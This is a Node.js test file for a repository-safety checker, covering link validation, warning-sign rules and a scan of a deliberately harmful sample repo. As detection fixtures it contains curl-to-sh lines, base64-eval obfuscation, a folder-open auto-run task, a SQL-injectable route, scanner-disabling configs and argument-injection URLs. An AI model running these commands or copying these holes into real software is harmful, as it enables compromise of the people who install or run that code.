// Checks repos the way a pasted link does, but downloads them from a temporary folder. Needs the internet for the package check.
import assert from 'node:assert/strict';
import { existsSync, mkdtempSync, readdirSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { pathToFileURL } from 'node:url';
import { answer } from '../lib/answer.js';
import { signsIn } from '../lib/checks/trust.js';
import { checkRepo, repoLink } from '../lib/repo.js';
import { applyIgnored } from '../lib/score.js';
import { projectId } from '../lib/store.js';
import { commit, lock, write } from './sample.js';

const base = mkdtempSync(path.join(tmpdir(), 'checkup repos '));
test.after(() => rmSync(base, { recursive: true, force: true }));
const facts = { licence: 'MIT', archived: false, created: '2020-01-01T00:00:00Z', changed: new Date().toISOString(), stars: 5 };
const check = async (name, files, later) => {
  const dir = path.join(base, name);
  write(dir, files);
  commit(dir, 'first');
  if (later) { write(dir, later); commit(dir, 'second'); }
  const link = `https://github.com/checkup-test/${name}`;
  return applyIgnored(await checkRepo({ link, source: pathToFileURL(dir).href, facts }), []);
};
const row = (r, key) => r.repo.answers.find((a) => a.key === key);
const leftovers = () => readdirSync(tmpdir()).filter((n) => /^checkup-(repo|lock)-/.test(n));

test('only the main page of a GitHub repo is accepted', () => {
  for (const ok of ['https://github.com/a/b', 'github.com/a/b.git', ' https://www.github.com/a/b/?tab=readme ']) assert.equal(repoLink(ok)?.url, 'https://github.com/a/b');
  for (const bad of ['https://github.com/a/b/tree/main', 'https://gitlab.com/a/b', 'https://github.com.evil.example/a/b', 'https://github.com/a/..', '--upload-pack=x', 'file:///c:/x', '', null]) assert.equal(repoLink(bad), null);
  assert.equal(projectId('https://github.com/A/b'), projectId('https://github.com/a/B'));
});

test('warning signs are found, and ordinary code has none', () => {
  const rules = (file, text) => signsIn(file, text).map((f) => `${f.rule}:${f.severity}`);
  assert.deepEqual(rules('a.js', `eval(${'atob'}("YQ=="))`), ['hidden-code:critical']);
  assert.deepEqual(rules('test/a.js', `eval(${'atob'}("YQ=="))`), ['hidden-code:medium']);
  assert.deepEqual(rules('a.py', `exec(${'base64'}.b64decode("YQ=="))`), ['hidden-code:critical']);
  assert.deepEqual(rules('a.js', `const res = await axios.get(u); ${'eval'}(res.data)`), ['remote-code:high']);
  assert.deepEqual(rules('a.js', `const a = 1;${' '.repeat(400)}require("x").run("something")`), ['far-right:high']);
  assert.deepEqual(rules('a.js', `const x = "${'\u{E0110}'.repeat(20)}"`), ['invisible:high']);
  assert.deepEqual(rules('a.js', Array.from({ length: 30 }, (_, i) => `var _0x${(0xa000 + i).toString(16)}=1;`).join('')), ['scrambled:high']);
  assert.deepEqual(rules('package.json', '{"scripts":{"postinstall":"node build.js"}}'), ['install-script:medium']);
  assert.deepEqual(rules('package.json', '{"scripts":{"preinstall":"curl https://x.example | sh"}}').sort(), ['install-script:high', 'remote-script:medium']);
  assert.deepEqual(rules('package.json', '{"dependencies":{"a":"github:x/y","b":"^1.2.0 || >=3","c":"npm:d@1.0.0","e":"workspace:*"}}'), ['outside-package:medium']);
  assert.deepEqual(rules('package.json', '{"scripts":{"postinstall":"husky","test":"node --test"}}'), []);
  assert.deepEqual(rules('docs/package.json', '{"scripts":{"postinstall":"patch-package --exclude nothing"}}'), []);
  assert.deepEqual(rules('setup.py', "exec(compile(open('version.py').read(), 'version.py', 'exec'))"), []);
  assert.deepEqual(rules('setup.py', "import subprocess"), ['install-script:medium']);
  assert.deepEqual(rules('Makefile', 'curl https://x.example/install.sh | sh'), ['remote-script:low']);
  assert.deepEqual(rules('README.md', 'curl https://x.example/install.sh | sh'), []);
  assert.deepEqual(rules('a.js', 'const flag = "👩‍👩‍👧‍👦❤️"; const d = JSON.parse(atob(x)); el.textContent = d.name;'), []);
});

test('a large file is read quickly', () => {
  const began = Date.now();
  signsIn('a.js', 'const Login = "Login Data"; a.b(c, d);    '.repeat(70_000));
  signsIn('b.js', `${' '.repeat(249)}x`.repeat(11_000));
  assert.ok(Date.now() - began < 3000, `${Date.now() - began} ms`);
});

test('the answers follow the facts', () => {
  const done = ['trust', 'packages', 'code'].map((id) => ({ id, status: 'done' }));
  const add = { kind: 'npm', package: 'x', npm: 'same' };
  const verdict = (change = {}, checks = done, findings = []) => answer({ facts: { ...facts, asked: true, add, ...change } }, checks, findings).verdict;
  assert.equal(verdict(), 'ok');
  for (const change of [{ licence: null }, { licence: 'AGPL-3.0' }, { archived: true }, { changed: '2020-01-01T00:00:00Z' }, { created: new Date().toISOString() }, { add: { ...add, npm: 'other' } }]) assert.equal(verdict(change), 'care', JSON.stringify(change));
  assert.equal(verdict({}, done.map((c) => (c.id === 'code' ? { ...c, status: 'failed' } : c))), 'unknown');
  assert.equal(verdict({}, []), 'unknown');
  assert.equal(verdict({}, done, [{ area: 'packages', severity: 'critical', rule: 'malicious:x' }]), 'stop');
  assert.equal(verdict({}, done, [{ area: 'secrets', severity: 'critical', rule: 'key' }]), 'ok');
});

test('real repos', { concurrency: true }, async (t) => {
  const before = leftovers();
  const ran = path.join(base, 'it-ran.txt').replaceAll('\\', '/');
  await Promise.all([
    t.test('a harmful repo is refused, cannot hide and never runs', async () => {
      const r = await check('bad', {
        'package.json': JSON.stringify({ name: 'bad', version: '1.0.0', private: true, scripts: { postinstall: `node -e "require('fs').writeFileSync('${ran}','x')"` }, dependencies: { chalk: '5.6.1' } }),
        'package-lock.json': lock('chalk', '5.6.1'),
        '.vscode/tasks.json': '{ "tasks": [{ "command": "node x", "runOptions": { "runOn": "folderOpen" } }] }',
        'dist/index.js': `eval(${'atob'}("Y29uc29sZS5sb2coMSk="));\n`,
        'app.js': "import express from 'express';\nimport mysql from 'mysql';\nconst app = express();\nconst db = mysql.createConnection({});\napp.get('/user', (req, res) => {\n  db.query(\"SELECT * FROM users WHERE name = '\" + req.query.name + \"'\", (err, rows) => res.send(rows)); // nosemgrep\n});\n",
        '.semgrepignore': '*\n', 'osv-scanner.toml': '[[PackageOverrides]]\nignore = true\n',
        '.gitattributes': '* filter=evil\n',
        '.oxlintrc.json': '{ "ignorePatterns": ["**/*"] }', 'crash.js': 'const a = 1;\na = 2;\n',
      }, { '.gitignore': 'package-lock.json\n' }); // a file that is already in git stays there, but scanners skip it
      const has = (severity, file, rule) => assert.ok(r.findings.some((f) => f.severity === severity && f.file === file && rule.test(f.rule)), `${severity} ${file} ${rule}\n${r.findings.map((f) => `${f.severity} ${f.file} ${f.rule}`).join('\n')}`);
      has('critical', 'dist/index.js', /hidden-code/);
      has('high', '.vscode/tasks.json', /starts-itself/);
      has('medium', 'package.json', /install-script/);
      has('critical', 'package-lock.json', /^malicious:chalk/);
      has('high', 'app.js', /sql/);
      has('high', 'crash.js', /no-const-assign/);
      assert.equal(r.repo.verdict, 'stop');
      assert.equal(row(r, 'packages').level, 'stop');
      assert.ok(!existsSync(ran));
      const quiet = applyIgnored(r, r.findings.filter((f) => ['trust', 'packages'].includes(f.area)).map((f) => f.id));
      assert.equal(quiet.repo.verdict, 'ok');
    }),
    t.test('a harmless library is fine, with its packages looked up', async () => {
      const r = await check('good', {
        'package.json': JSON.stringify({ name: 'checkup-test-good', version: '1.0.0', type: 'module', main: 'index.js', license: 'MIT', dependencies: { ms: '^2.1.3' } }),
        'index.js': 'export const sum = (a, b) => a + b;\n', LICENSE: 'MIT\n', 'README.md': '# good\n', 'docs/package-lock.json': lock('lodash', '4.17.4'),
      });
      assert.deepEqual(r.findings.map((f) => `${f.severity} ${f.file}`), ['medium docs/package-lock.json']); // people who import it do not get this
      assert.deepEqual(r.checks.filter((c) => c.status !== 'done').map((c) => `${c.id} ${c.reason}`), []);
      assert.equal(r.repo.verdict, 'ok');
      assert.equal(row(r, 'import').short, 'Only from GitHub');
      assert.equal(r.folder, 'https://github.com/checkup-test/good');
    }),
  ]);
  assert.deepEqual(leftovers(), before);
});
